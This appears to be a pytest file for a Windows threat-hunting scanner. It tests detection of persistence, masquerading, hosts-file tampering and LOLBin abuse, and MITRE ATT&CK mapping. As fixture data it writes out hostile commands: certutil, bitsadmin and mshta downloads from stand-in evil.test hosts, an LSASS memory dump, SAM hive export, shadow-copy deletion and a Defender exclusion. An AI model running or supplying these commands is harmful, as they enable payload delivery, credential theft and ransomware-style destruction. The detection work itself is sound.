import sys
from pathlib import Path

from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.main import app  # noqa: E402
from backend.modules.anomaly_scan import (  # noqa: E402
    SEVERITY_ORDER,
    _check_hosts_file,
    _check_process_anomalies,
    _format_com_handler_command,
    _is_external_ip,
    _is_suspicious_com_handler,
    _is_suspicious_persistence_command,
    _is_suspicious_scheduled_task_command,
    _parse_custom_hosts_entries,
)
from backend.schemas import AnomalyScanResponse  # noqa: E402

client = TestClient(app)


def test_anomaly_scan_returns_200_and_valid_schema():
    response = client.get("/api/v1/anomaly-scan")
    assert response.status_code == 200

    data = response.json()
    parsed = AnomalyScanResponse.model_validate(data)

    assert parsed.total_processes_inspected > 0
    assert parsed.scan_duration_seconds >= 0
    assert parsed.high_risk_count == sum(1 for f in parsed.findings if f.severity in ("Critical", "High"))
    assert parsed.medium_risk_count == sum(1 for f in parsed.findings if f.severity == "Medium")
    assert parsed.low_risk_count == sum(1 for f in parsed.findings if f.severity == "Low")
    assert parsed.high_risk_count + parsed.medium_risk_count + parsed.low_risk_count == len(parsed.findings)

    # Verify findings are sorted High -> Medium -> Low
    ranks = [SEVERITY_ORDER[f.severity] for f in parsed.findings]
    assert ranks == sorted(ranks)


def test_anomaly_heuristics_unit_checks():
    fake_procs = {
        100: {"pid": 100, "ppid": 4, "name": "winword.exe", "exe": r"C:\Program Files\Office\WINWORD.EXE", "cmdline": ""},
        200: {
            "pid": 200,
            "ppid": 100,
            "name": "powershell.exe",
            "exe": r"C:\Users\Public\powershell.exe",
            "cmdline": "powershell.exe -enc SQBFAFgA",
        },
        300: {"pid": 300, "ppid": 100, "name": "svchost.exe", "exe": r"C:\Windows\System32\svchost.exe", "cmdline": ""},
    }
    findings = _check_process_anomalies(fake_procs)
    categories = {(f.severity, f.category) for f in findings}

    assert ("High", "Parent-Child Anomaly") in categories
    assert ("Medium", "Parent-Child Anomaly") in categories
    assert ("Medium", "Suspicious Path") in categories

    assert _is_external_ip("8.8.8.8") is True
    assert _is_external_ip("127.0.0.1") is False
    assert _is_external_ip("::1") is False
    assert _is_external_ip("10.0.0.5") is False
    assert _is_external_ip("192.168.1.10") is False
    assert _is_external_ip("172.16.0.1") is False

    assert _is_suspicious_persistence_command(r"C:\Users\Public\dropper.exe") is True
    assert _is_suspicious_persistence_command(r"powershell.exe -WindowStyle Hidden") is True
    assert _is_suspicious_persistence_command(r"C:\Program Files\App\updater.exe") is False

    assert _is_suspicious_scheduled_task_command(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File x.ps1") is True
    assert _is_suspicious_scheduled_task_command(r"C:\Users\Alice\AppData\Roaming\helper.exe") is True
    assert _is_suspicious_scheduled_task_command(r"C:\Program Files\Vendor\updater.exe --silent") is False


def test_process_masquerading_detection():
    fake_procs = {
        50: {"pid": 50, "ppid": 4, "name": "services.exe", "exe": r"C:\Windows\System32\services.exe", "cmdline": ""},
        51: {"pid": 51, "ppid": 50, "name": "svchost.exe", "exe": r"C:\Windows\System32\svchost.exe", "cmdline": ""},
        52: {"pid": 52, "ppid": 50, "name": "svchost.exe", "exe": r"C:\Users\Public\svchost.exe", "cmdline": ""},
        53: {"pid": 53, "ppid": 4, "name": "explorer.exe", "exe": r"C:\Windows\explorer.exe", "cmdline": ""},
        54: {"pid": 54, "ppid": 4, "name": "explorer.exe", "exe": r"C:\Temp\explorer.exe", "cmdline": ""},
    }
    findings = _check_process_anomalies(fake_procs)
    masq = [f for f in findings if f.category == "Process Masquerading"]

    assert len(masq) == 2
    assert all(f.severity == "High" for f in masq)
    flagged_pids = {f.pid for f in masq}
    assert flagged_pids == {52, 54}
    assert 51 not in flagged_pids
    assert 53 not in flagged_pids


def test_dangerous_command_line_detection():
    fake_procs = {
        10: {
            "pid": 10,
            "ppid": 4,
            "name": "vssadmin.exe",
            "exe": r"C:\Windows\System32\vssadmin.exe",
            "cmdline": "vssadmin delete shadows /all /quiet",
        },
        11: {
            "pid": 11,
            "ppid": 4,
            "name": "certutil.exe",
            "exe": r"C:\Windows\System32\certutil.exe",
            "cmdline": "certutil.exe -urlcache -split -f http://evil.example/a.exe a.exe",
        },
        12: {
            "pid": 12,
            "ppid": 4,
            "name": "bcdedit.exe",
            "exe": r"C:\Windows\System32\bcdedit.exe",
            "cmdline": "bcdedit /set {default} recoveryenabled no",
        },
        13: {
            "pid": 13,
            "ppid": 4,
            "name": "notepad.exe",
            "exe": r"C:\Windows\System32\notepad.exe",
            "cmdline": "notepad.exe C:\\docs\\notes.txt",
        },
    }
    findings = _check_process_anomalies(fake_procs)
    cmd_findings = {f.pid: f for f in findings if f.category == "Suspicious Command Line"}

    assert 10 in cmd_findings and cmd_findings[10].severity == "High"
    assert "vssadmin delete shadows" in cmd_findings[10].evidence.lower()

    assert 11 in cmd_findings and cmd_findings[11].severity == "Medium"
    assert "-urlcache" in cmd_findings[11].evidence.lower()

    assert 12 in cmd_findings and cmd_findings[12].severity == "High"
    assert 13 not in cmd_findings


def test_hosts_file_parser_and_check(tmp_path: Path):
    clean_hosts = tmp_path / "hosts_clean"
    clean_hosts.write_text(
        "# Standard Windows hosts file\n"
        "\n"
        "127.0.0.1 localhost\n"
        "::1       localhost # IPv6 loopback\n",
        encoding="utf-8",
    )
    assert _parse_custom_hosts_entries(clean_hosts.read_text(encoding="utf-8")) == []
    assert _check_hosts_file(str(clean_hosts)) == []

    tampered_hosts = tmp_path / "hosts_tampered"
    tampered_hosts.write_text(
        "# Comment line\n"
        "127.0.0.1 localhost\n"
        "0.0.0.0 update.microsoft.com\n"
        "198.51.100.42 banking.example.com # redirect\n",
        encoding="utf-8",
    )
    findings = _check_hosts_file(str(tampered_hosts))
    assert len(findings) == 1
    finding = findings[0]
    assert finding.severity == "Medium"
    assert finding.category == "Hosts File Anomaly"
    assert finding.process_name == "System"
    assert finding.pid == 0
    assert "0.0.0.0 update.microsoft.com" in finding.evidence
    assert "198.51.100.42 banking.example.com" in finding.evidence


def test_com_handler_formatting_and_suspicious_detection():
    clsid = "{12345678-1234-1234-1234-1234567890AB}"
    resolved_appdata = r"C:\Users\Alice\AppData\Local\evil.dll"
    resolved_temp = r"C:\Windows\Temp\implant.dll"
    resolved_legit = r"C:\Windows\System32\legit.dll"

    assert (
        _format_com_handler_command(clsid, resolved_appdata)
        == f"COM Handler: {clsid} -> {resolved_appdata}"
    )
    assert _format_com_handler_command(clsid, None) == f"COM Handler: {clsid}"

    assert _is_suspicious_com_handler(resolved_appdata, is_hkcu_override=False) is True
    assert _is_suspicious_com_handler(resolved_temp, is_hkcu_override=False) is True
    assert _is_suspicious_com_handler(resolved_legit, is_hkcu_override=True) is True
    assert _is_suspicious_com_handler(resolved_legit, is_hkcu_override=False) is False
    assert _is_suspicious_com_handler(None, is_hkcu_override=False) is False


def test_ifeo_debugger_detection(monkeypatch):
    from types import SimpleNamespace
    from backend.modules import anomaly_scan

    class _FakeKey:
        def __init__(self, path: str):
            self.path = path

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

    fake_tree = {
        r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options": ["sethc.exe", "customapp.exe", "benign.exe"],
        r"SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Image File Execution Options": [],
    }
    fake_values = {
        (r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe", "Debugger"): r"C:\Windows\System32\cmd.exe",
        (r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\customapp.exe", "Debugger"): r"C:\Temp\evil_dbg.exe",
    }

    class _FakeWinreg:
        HKEY_LOCAL_MACHINE = 1
        KEY_READ = 2

        @staticmethod
        def OpenKey(hive, subkey, reserved=0, access=0):
            if isinstance(hive, _FakeKey):
                return _FakeKey(f"{hive.path}\\{subkey}")
            if subkey in fake_tree:
                return _FakeKey(subkey)
            raise FileNotFoundError(subkey)

        @staticmethod
        def EnumKey(key, index):
            subs = fake_tree.get(key.path, [])
            if index >= len(subs):
                raise OSError("No more keys")
            return subs[index]

        @staticmethod
        def QueryValueEx(key, name):
            if (key.path, name) in fake_values:
                return fake_values[(key.path, name)], 1
            raise FileNotFoundError(name)

    monkeypatch.setattr(anomaly_scan, "winreg", _FakeWinreg)

    entries, findings = anomaly_scan._check_ifeo_debuggers()
    assert len(entries) == 2
    assert all(e.location == "IFEO Debugger" and e.is_suspicious is True for e in entries)

    by_name = {f.process_name: f for f in findings}
    assert by_name["sethc.exe"].severity == "Critical"
    assert by_name["customapp.exe"].severity == "High"


def test_winlogon_shell_and_userinit_detection(monkeypatch):
    from backend.modules import anomaly_scan

    def _make_fake_winreg(shell_val: str, userinit_val: str):
        class _FakeKey:
            def __enter__(self):
                return self

            def __exit__(self, exc_type, exc, tb):
                return False

        class _FakeWinreg:
            HKEY_LOCAL_MACHINE = 1
            KEY_READ = 2

            @staticmethod
            def OpenKey(hive, subkey, reserved=0, access=0):
                return _FakeKey()

            @staticmethod
            def QueryValueEx(key, name):
                if name == "Shell":
                    return shell_val, 1
                if name == "Userinit":
                    return userinit_val, 1
                raise FileNotFoundError(name)

        return _FakeWinreg

    # 1. Clean baseline
    monkeypatch.setattr(
        anomaly_scan,
        "winreg",
        _make_fake_winreg("explorer.exe", r"C:\Windows\system32\userinit.exe,"),
    )
    entries_ok, findings_ok = anomaly_scan._check_winlogon_persistence()
    assert len(entries_ok) == 2
    assert all(e.location == "Winlogon" and e.is_suspicious is False for e in entries_ok)
    assert findings_ok == []

    # 2. Tampered Shell & Userinit
    monkeypatch.setattr(
        anomaly_scan,
        "winreg",
        _make_fake_winreg(
            r"explorer.exe, C:\Users\Public\backdoor.exe",
            r"C:\Windows\system32\userinit.exe, C:\Temp\implant.exe,",
        ),
    )
    entries_bad, findings_bad = anomaly_scan._check_winlogon_persistence()
    assert len(entries_bad) == 2
    assert all(e.location == "Winlogon" and e.is_suspicious is True for e in entries_bad)
    assert len(findings_bad) == 2
    assert all(f.severity == "Critical" for f in findings_bad)


def test_wmi_event_subscription_detection(monkeypatch):
    import json
    from types import SimpleNamespace
    from backend.modules import anomaly_scan

    fake_payload = {
        "Filters": [{"Name": "EvilFilter", "Query": "SELECT * FROM __InstanceModificationEvent"}],
        "CommandLineConsumers": [
            {
                "Name": "EvilCmdConsumer",
                "ExecutablePath": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLineTemplate": "powershell.exe -NoP -W Hidden -Enc SQBFAFgA",
            }
        ],
        "ActiveScriptConsumers": [
            {
                "Name": "EvilScriptConsumer",
                "ScriptingEngine": "VBScript",
                "ScriptFileName": "",
                "ScriptText": 'CreateObject("WScript.Shell").Run "calc.exe"',
            }
        ],
        "Bindings": [
            {
                "Filter": '__EventFilter.Name="SCM Event Log Filter"',
                "Consumer": 'NTEventLogEventConsumer.Name="SCM Event Log Consumer"',
            }
        ],
    }

    monkeypatch.setattr(anomaly_scan.os, "name", "nt")
    monkeypatch.setattr(
        anomaly_scan.subprocess,
        "run",
        lambda *a, **kw: SimpleNamespace(returncode=0, stdout=json.dumps(fake_payload)),
    )

    entries, findings = anomaly_scan._check_wmi_subscriptions()
    assert len(entries) == 2
    assert all(e.location == "WMI Event Subscription" and e.is_suspicious is True for e in entries)
    assert {e.name for e in entries} == {"EvilCmdConsumer", "EvilScriptConsumer"}
    assert len(findings) == 2
    assert all(f.severity == "High" for f in findings)


def test_hunt_behavioral_parent_child_anomalies():
    from backend.modules.anomaly_scan import _hunt_behavioral_process_anomalies

    fake_procs = {
        10: {"pid": 10, "ppid": 4, "name": "winword.exe", "exe": r"C:\Program Files\Office\WINWORD.EXE", "cmdline": ""},
        11: {"pid": 11, "ppid": 10, "name": "powershell.exe", "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "cmdline": "powershell.exe -NoP"},
        20: {"pid": 20, "ppid": 4, "name": "explorer.exe", "exe": r"C:\Windows\explorer.exe", "cmdline": ""},
        21: {"pid": 21, "ppid": 20, "name": "svchost.exe", "exe": r"C:\Windows\System32\svchost.exe", "cmdline": "svchost.exe -k netsvcs"},
        30: {"pid": 30, "ppid": 4, "name": "lsass.exe", "exe": r"C:\Windows\System32\lsass.exe", "cmdline": ""},
        31: {"pid": 31, "ppid": 30, "name": "cmd.exe", "exe": r"C:\Windows\System32\cmd.exe", "cmdline": "cmd.exe"},
        40: {"pid": 40, "ppid": 4, "name": "wmiprvse.exe", "exe": r"C:\Windows\System32\wbem\WmiPrvSE.exe", "cmdline": ""},
        41: {"pid": 41, "ppid": 40, "name": "cmd.exe", "exe": r"C:\Windows\System32\cmd.exe", "cmdline": "cmd.exe /c whoami"},
        50: {"pid": 50, "ppid": 4, "name": "services.exe", "exe": r"C:\Windows\System32\services.exe", "cmdline": ""},
        51: {"pid": 51, "ppid": 50, "name": "svchost.exe", "exe": r"C:\Windows\System32\svchost.exe", "cmdline": "svchost.exe -k LocalService"},
    }

    findings = _hunt_behavioral_process_anomalies(fake_procs)
    pc_by_pid = {f.pid: f for f in findings if f.category == "Parent-Child Anomaly"}

    assert 11 in pc_by_pid and pc_by_pid[11].severity == "Critical"
    assert 21 in pc_by_pid and pc_by_pid[21].severity == "Critical"
    assert 31 in pc_by_pid and pc_by_pid[31].severity == "Critical"
    assert 41 in pc_by_pid and pc_by_pid[41].severity == "High"
    assert 51 not in pc_by_pid


def test_hunt_behavioral_lolbin_command_lines():
    from backend.modules.anomaly_scan import _hunt_behavioral_process_anomalies

    fake_procs = {
        101: {"pid": 101, "ppid": 4, "name": "certutil.exe", "exe": r"C:\Windows\System32\certutil.exe", "cmdline": "certutil.exe -urlcache -split -f http://evil.test/drop.exe C:\\Temp\\drop.exe"},
        102: {"pid": 102, "ppid": 4, "name": "vssadmin.exe", "exe": r"C:\Windows\System32\vssadmin.exe", "cmdline": "vssadmin.exe delete shadows /all /quiet"},
        103: {"pid": 103, "ppid": 4, "name": "rundll32.exe", "exe": r"C:\Windows\System32\rundll32.exe", "cmdline": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full"},
        104: {"pid": 104, "ppid": 4, "name": "mshta.exe", "exe": r"C:\Windows\System32\mshta.exe", "cmdline": "mshta.exe http://evil.test/payload.hta"},
        105: {"pid": 105, "ppid": 4, "name": "reg.exe", "exe": r"C:\Windows\System32\reg.exe", "cmdline": "reg save HKLM\\SAM C:\\Temp\\sam.hiv"},
        106: {"pid": 106, "ppid": 4, "name": "bitsadmin.exe", "exe": r"C:\Windows\System32\bitsadmin.exe", "cmdline": "bitsadmin /transfer myjob http://evil.test/a.exe C:\\Temp\\a.exe"},
        107: {"pid": 107, "ppid": 4, "name": "powershell.exe", "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "cmdline": "powershell.exe -enc SQBFAFgA"},
    }

    findings = _hunt_behavioral_process_anomalies(fake_procs)
    lol_by_pid = {f.pid: f for f in findings if f.category == "LOLBin Abuse"}

    assert lol_by_pid[101].severity == "High"
    assert lol_by_pid[102].severity == "Critical"
    assert lol_by_pid[103].severity == "Critical"
    assert lol_by_pid[104].severity == "Critical"
    assert lol_by_pid[105].severity == "Critical"
    assert lol_by_pid[106].severity == "High"
    assert lol_by_pid[107].severity == "High"


def test_execution_artifacts_bam_ps_history_and_motw(monkeypatch, tmp_path: Path):
    import struct
    from backend.modules import anomaly_scan

    # 1. BAM FILETIME binary parsing & deleted_from_disk flagging
    # 2026-01-15 12:00:00 UTC in Windows FILETIME (100ns ticks since 1601-01-01)
    unix_ts = 1768478400
    filetime_val = int((unix_ts + 11644473600) * 10_000_000)
    raw_ft_bytes = struct.pack("<Q", filetime_val) + b"\x00" * 16
    assert anomaly_scan._parse_filetime_bytes(raw_ft_bytes) == "2026-01-15 12:00:00"

    class _FakeKey:
        def __init__(self, path):
            self.path = path

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

    bam_root = r"SYSTEM\CurrentControlSet\Services\bam\State\UserSettings"
    sid_subkey = "S-1-5-21-123456-1001"
    bam_values = [
        (r"\Device\HarddiskVolume3\Users\Public\deleted_tool.exe", raw_ft_bytes, 3),
        (r"\Device\HarddiskVolume3\Windows\System32\notepad.exe", raw_ft_bytes, 3),
        ("SequenceNumber", 1, 4),
    ]

    class _FakeWinreg:
        HKEY_LOCAL_MACHINE = 1
        KEY_READ = 2
        REG_BINARY = 3

        @staticmethod
        def OpenKey(hive, subkey, reserved=0, access=0):
            if isinstance(hive, _FakeKey):
                return _FakeKey(f"{hive.path}\\{subkey}")
            if subkey == bam_root:
                return _FakeKey(subkey)
            raise FileNotFoundError(subkey)

        @staticmethod
        def EnumKey(key, index):
            if key.path == bam_root and index == 0:
                return sid_subkey
            raise OSError("No more keys")

        @staticmethod
        def EnumValue(key, index):
            if key.path == f"{bam_root}\\{sid_subkey}" and index < len(bam_values):
                return bam_values[index]
            raise OSError("No more values")

    monkeypatch.setattr(anomaly_scan, "winreg", _FakeWinreg)

    bam_entries = anomaly_scan._collect_bam_dam_artifacts(
        device_map={r"\device\harddiskvolume3": "C:"},
        path_exists_fn=lambda p: p.lower().endswith("notepad.exe"),
    )
    assert len(bam_entries) == 2
    deleted_entry = next(e for e in bam_entries if "deleted_tool.exe" in e.target)
    assert deleted_entry.source == "BAM"
    assert deleted_entry.target == r"C:\Users\Public\deleted_tool.exe"
    assert deleted_entry.timestamp == "2026-01-15 12:00:00"
    assert deleted_entry.deleted_from_disk is True
    assert deleted_entry.is_suspicious is True
    assert "no longer exists on disk" in deleted_entry.risk_reason.lower()

    normal_entry = next(e for e in bam_entries if "notepad.exe" in e.target)
    assert normal_entry.deleted_from_disk is False
    assert normal_entry.is_suspicious is False

    # 2. PowerShell ConsoleHost_history.txt suspicious command extraction
    ps_hist = tmp_path / "ConsoleHost_history.txt"
    ps_hist.write_text(
        "Get-Date\n"
        "powershell.exe -enc SQBFAFgA\n"
        "Add-MpPreference -ExclusionPath C:\\Temp\n"
        "ls\n",
        encoding="utf-8",
    )
    ps_entries = anomaly_scan._collect_powershell_history_artifacts(history_paths=[str(ps_hist)])
    susp_ps = [e for e in ps_entries if e.is_suspicious]
    assert len(susp_ps) == 2
    assert all(e.source == "PowerShell History" for e in susp_ps)
    assert any("-enc" in e.target for e in susp_ps)
    assert any("Add-MpPreference" in e.target for e in susp_ps)

    # 3. Mark of the Web (Zone.Identifier ADS) HostUrl parsing
    downloads_dir = tmp_path / "Downloads"
    downloads_dir.mkdir()
    sample_exe = downloads_dir / "invoice_viewer.exe"
    sample_exe.write_bytes(b"MZ")

    ads_map = {
        str(sample_exe): "[ZoneTransfer]\nZoneId=3\nReferrerUrl=https://mail.example.com/\nHostUrl=https://cdn.evil.test/invoice_viewer.exe\n"
    }
    motw_entries = anomaly_scan._collect_motw_artifacts(
        scan_dirs=[str(downloads_dir)],
        read_ads_fn=lambda p: ads_map.get(p),
    )
    assert len(motw_entries) == 1
    assert motw_entries[0].source == "Mark of the Web"
    assert motw_entries[0].is_suspicious is True
    assert "https://cdn.evil.test/invoice_viewer.exe" in motw_entries[0].details


def test_anomaly_findings_populate_mitre_techniques(tmp_path):
    from backend.modules import anomaly_scan

    fake_procs = {
        10: {"pid": 10, "ppid": 4, "name": "winword.exe", "exe": r"C:\Program Files\Office\WINWORD.EXE", "cmdline": ""},
        11: {"pid": 11, "ppid": 10, "name": "powershell.exe", "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "cmdline": "powershell.exe -enc SQBFAFgA"},
        12: {"pid": 12, "ppid": 4, "name": "rundll32.exe", "exe": r"C:\Windows\System32\rundll32.exe", "cmdline": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 650 C:\Temp\lsass.dmp full"},
        13: {"pid": 13, "ppid": 4, "name": "reg.exe", "exe": r"C:\Windows\System32\reg.exe", "cmdline": r"reg save hklm\sam C:\Temp\sam.hiv"},
        14: {"pid": 14, "ppid": 4, "name": "vssadmin.exe", "exe": r"C:\Windows\System32\vssadmin.exe", "cmdline": "vssadmin delete shadows /all /quiet"},
        15: {"pid": 15, "ppid": 4, "name": "certutil.exe", "exe": r"C:\Windows\System32\certutil.exe", "cmdline": "certutil -urlcache -f http://evil.test/p.exe p.exe"},
        16: {"pid": 16, "ppid": 4, "name": "mshta.exe", "exe": r"C:\Windows\System32\mshta.exe", "cmdline": "mshta.exe http://evil.test/a.hta"},
        17: {"pid": 17, "ppid": 4, "name": "rundll32.exe", "exe": r"C:\Windows\System32\rundll32.exe", "cmdline": r"rundll32.exe C:\Users\Public\evil.dll,Run"},
        18: {"pid": 18, "ppid": 10, "name": "svchost.exe", "exe": r"C:\Users\Public\svchost.exe", "cmdline": ""},
    }

    ioa_findings = anomaly_scan._hunt_behavioral_process_anomalies(fake_procs)
    by_pid = {}
    for f in ioa_findings:
        by_pid.setdefault(f.pid, set()).update(f.mitre_techniques)

    assert {"T1566.001", "T1059", "T1059.001"}.issubset(by_pid[11])
    assert "T1003.001" in by_pid[12]
    assert "T1003.002" in by_pid[13]
    assert "T1490" in by_pid[14]
    assert "T1105" in by_pid[15]
    assert "T1218.005" in by_pid[16]
    assert "T1218.011" in by_pid[17]
    assert "T1036.005" in by_pid[18]

    # Persistence & hosts file mappings
    assert anomaly_scan.map_mitre_techniques("Persistence", "Active WMI CommandLineEventConsumer permanent event subscription detected in root\\subscription.") == ["T1546.003"]
    assert anomaly_scan.map_mitre_techniques("Persistence", "IFEO Debugger hijack configured on critical system/accessibility binary 'sethc.exe'.") == ["T1546.012"]
    assert anomaly_scan.map_mitre_techniques("Persistence", "Winlogon Shell deviates from expected baseline.") == ["T1547.004"]
    assert anomaly_scan.map_mitre_techniques("Persistence", "Suspicious autorun registry entry found in HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run.") == ["T1547.001"]
    assert anomaly_scan.map_mitre_techniques("Persistence", "Suspicious active scheduled task found in Scheduled Task (\\).") == ["T1053.005"]

    hosts_file = tmp_path / "hosts"
    hosts_file.write_text("127.0.0.1 localhost\n198.51.100.5 bank.example.com\n", encoding="utf-8")
    hosts_findings = _check_hosts_file(str(hosts_file))
    assert len(hosts_findings) == 1
    assert hosts_findings[0].mitre_techniques == ["T1565.001"]


def test_known_app_key_tagging():
    from backend.modules.anomaly_scan import _apply_known_app_tags, detect_known_app_key
    from backend.schemas import AnomalyFinding

    # Electron apps
    for proc in ("Antigravity.exe", "Code.exe", "Discord.exe", "Slack.exe", "Teams.exe", "ollama app.exe"):
        assert detect_known_app_key(process_name=proc) == "electron_app"

    # Edge WebView2
    assert detect_known_app_key(process_name="msedgewebview2.exe") == "edge_webview2"
    assert detect_known_app_key(process_name="olk.exe") == "edge_webview2"
    assert detect_known_app_key(process_name="OneDrive.exe") == "edge_webview2"
    assert detect_known_app_key(process_name="host.exe", evidence=r"C:\Users\Alice\AppData\Local\EBWebView\Default") == "edge_webview2"

    # Remote Admin (RMM)
    for proc in ("AnyDesk.exe", "TeamViewer.exe", "RustDesk.exe", "ScreenConnect.ClientService.exe"):
        assert detect_known_app_key(process_name=proc) == "remote_admin"

    # Web Browsers
    for proc in ("Helium", "chrome.exe", "msedge.exe", "Brave", "opera.exe", "vivaldi.exe", "Zen", "firefox.exe"):
        assert detect_known_app_key(process_name=proc) == "web_browser"

    # Non-known or malicious processes should not be tagged as web_browser even if evidence mentions Chrome
    assert detect_known_app_key(process_name="evil_stealer.exe", evidence=r"C:\Users\Alice\AppData\Local\Google\Chrome\Login Data") is None
    assert detect_known_app_key(process_name="citizen.exe") is None
    assert detect_known_app_key(process_name="knowledge.exe") is None

    # End-to-end _apply_known_app_tags on AnomalyFinding list
    findings = [
        AnomalyFinding(
            severity="Medium",
            category="Credential Theft",
            process_name="msedgewebview2.exe",
            pid=4321,
            reason="WebView2 accessing EBWebView profile",
            evidence=r"C:\Users\Alice\AppData\Local\Microsoft\Olk\EBWebView",
        ),
        AnomalyFinding(
            severity="Low",
            category="Credential Posture",
            process_name="Helium",
            pid=None,
            reason="Browser profile lacks ABE",
            evidence=r"C:\Users\Alice\AppData\Local\Helium\User Data",
        ),
        AnomalyFinding(
            severity="High",
            category="Suspicious Path",
            process_name="dropper.exe",
            pid=9999,
            reason="Executing from Temp",
            evidence=r"C:\Users\Alice\AppData\Local\Temp\dropper.exe",
        ),
    ]
    tagged = _apply_known_app_tags(findings)
    assert tagged[0].known_app_key == "edge_webview2"
    assert tagged[1].known_app_key == "web_browser"
    assert tagged[2].known_app_key is None


def test_frontend_module3_cancellable_scan_and_bilingual_i18n():
    html_path = PROJECT_ROOT / "frontend" / "index.html"
    content = html_path.read_text(encoding="utf-8")

    # Cancel button & non-error notice in Tab 3
    assert 'id="anom-cancel-btn"' in content
    assert 'data-i18n="anomCancelBtn"' in content
    assert 'id="anom-cancel-notice"' in content
    assert 'data-i18n="anomCancelledNotice"' in content

    # Both EN and TR I18N keys present
    assert "anomCancelBtn: 'Cancel'" in content
    assert "anomCancelledNotice: 'Anomaly scan cancelled.'" in content
    assert "anomCancelBtn: 'İptal'" in content
    assert "anomCancelledNotice: 'Anomali taraması iptal edildi.'" in content

    # AbortController + fetch/ReadableStream SSE + clean AbortError handling
    assert "let anomAbortController = null;" in content
    assert "function resetAnomProgressBarImmediate()" in content
    assert "anomAbortController.abort();" in content
    assert "consumeSSEStream(" in content
    assert "/api/v1/anomaly-scan/stream?include_memory_scan=" in content
    assert "err.name === 'AbortError'" in content
